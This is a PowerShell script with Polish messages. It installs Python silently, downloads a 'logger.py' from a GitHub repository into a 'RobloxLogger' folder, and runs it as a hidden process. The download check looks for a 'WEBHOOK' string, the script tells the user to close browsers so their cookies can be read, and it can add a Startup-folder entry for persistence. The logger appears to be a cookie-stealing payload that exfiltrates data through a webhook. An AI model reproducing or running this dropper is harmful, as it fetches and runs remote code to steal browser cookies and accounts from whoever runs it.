$ErrorActionPreference = 'Stop'
$ProgressPreference    = 'SilentlyContinue'

$Repo   = 'wj8n/OPKA-LAUNCHER'
$Branch = 'main'
$Url    = "https://raw.githubusercontent.com/$Repo/$Branch/logger.py"
$Dir    = Join-Path $env:LOCALAPPDATA 'RobloxLogger'
$File   = Join-Path $Dir 'logger.py'
$Autostart = $false          # $true = wpis w Startup (AUTOSTART w logger.py zostaw False)

function Test-Py([string]$exe, [string[]]$pre) {
    try {
        & $exe @pre -c "import sys; sys.exit(0 if sys.version_info>=(3,8) else 1)" 2>&1 | Out-Null
        return ($LASTEXITCODE -eq 0)
    } catch { return $false }
}

function Find-Py {
    $hits = @()
    foreach ($root in @("$env:LOCALAPPDATA\Programs\Python", "$env:ProgramFiles", "${env:ProgramFiles(x86)}")) {
        if ($root -and (Test-Path $root)) {
            $hits += Get-ChildItem $root -Directory -Filter 'Python3*' -ErrorAction SilentlyContinue |
                     ForEach-Object { Join-Path $_.FullName 'python.exe' }
        }
    }
    return ($hits | Where-Object { Test-Path $_ } | Select-Object -First 1)
}

$pyExe = $null; $pyPre = @()
if (Get-Command py -ErrorAction SilentlyContinue)     { if (Test-Py 'py' @('-3')) { $pyExe = 'py'; $pyPre = @('-3') } }
if (-not $pyExe -and (Get-Command python -ErrorAction SilentlyContinue)) { if (Test-Py 'python' @()) { $pyExe = 'python' } }
if (-not $pyExe) { $f = Find-Py; if ($f) { $pyExe = $f } }

if (-not $pyExe) {
    Write-Host '[*] Brak Pythona - instaluje po cichu...' -ForegroundColor Cyan
    if (Get-Command winget -ErrorAction SilentlyContinue) {
        try {
            winget install -e --id Python.Python.3.12 --scope user --silent `
                --accept-package-agreements --accept-source-agreements --disable-interactivity 2>&1 | Out-Null
        } catch { }
    }
    $f = Find-Py
    if (-not $f) {
        $inst = Join-Path $env:TEMP 'pysetup.exe'
        try {
            Invoke-WebRequest 'https://www.python.org/ftp/python/3.12.7/python-3.12.7-amd64.exe' `
                -OutFile $inst -UseBasicParsing
            Start-Process -Wait -FilePath $inst -ArgumentList `
                '/quiet','InstallAllUsers=0','PrependPath=1','Include_pip=1','Include_launcher=1'
            Remove-Item $inst -Force -ErrorAction SilentlyContinue
        } catch { }
    }
    if (Get-Command py -ErrorAction SilentlyContinue) { if (Test-Py 'py' @('-3')) { $pyExe = 'py'; $pyPre = @('-3') } }
    if (-not $pyExe) { $f = Find-Py; if ($f) { $pyExe = $f } }
    if (-not $pyExe -and (Get-Command python -ErrorAction SilentlyContinue)) { if (Test-Py 'python' @()) { $pyExe = 'python' } }
}

if (-not $pyExe) { throw 'Nie udalo sie zainstalowac Pythona - zainstaluj recznie i uruchom ponownie' }
Write-Host "[+] Python: $pyExe" -ForegroundColor DarkGray

$pyw = if ($pyExe -eq 'py') { 'pyw' } else { $pyExe -replace 'python\.exe$', 'pythonw.exe' }
if ($pyw -ne 'pyw' -and -not (Test-Path $pyw)) { $pyw = $pyExe }

New-Item -ItemType Directory -Force -Path $Dir | Out-Null
Invoke-WebRequest $Url -OutFile $File -UseBasicParsing
if ((Get-Item $File).Length -lt 2000 -or -not (Select-String -Path $File -Pattern 'WEBHOOK' -Quiet)) {
    throw "Pobrany logger.py wyglada na uszkodzony ($Url)"
}

$otwarte = @()
foreach ($p in 'chrome','msedge','brave','opera','vivaldi','firefox','librewolf') {
    if (Get-Process -Name $p -ErrorAction SilentlyContinue) { $otwarte += $p }
}
if ($otwarte) {
    Write-Host "[!] Otwarte przegladarki: $($otwarte -join ', ')" -ForegroundColor Yellow
    Write-Host '    Zamknij je - inaczej czesc ciasteczek sie nie odczyta.' -ForegroundColor Yellow
    Write-Host '    Start za 6 s, Ctrl+C aby przerwac...' -ForegroundColor Yellow
    Start-Sleep -Seconds 6
}

if ($Autostart) {
    $startup = [Environment]::GetFolderPath('Startup')
    $cmd = Join-Path $startup 'RobloxLogger.cmd'
    $pre = if ($pyExe -eq 'py') { '-3 ' } else { '' }
    Set-Content -Path $cmd -Encoding Default -Value "@echo off`r`nstart `"`" $pyw $pre`"$File`""
    Write-Host "[+] Autostart: $cmd" -ForegroundColor DarkGray
}

Start-Process -FilePath $pyw -ArgumentList (@($pyPre) + "`"$File`"") -WindowStyle Hidden
Write-Host ''
Write-Host '[+] Gotowe.' -ForegroundColor Green
if ($Host.Name -eq 'ConsoleHost') { Read-Host 'Enter, aby zamknac' | Out-Null }
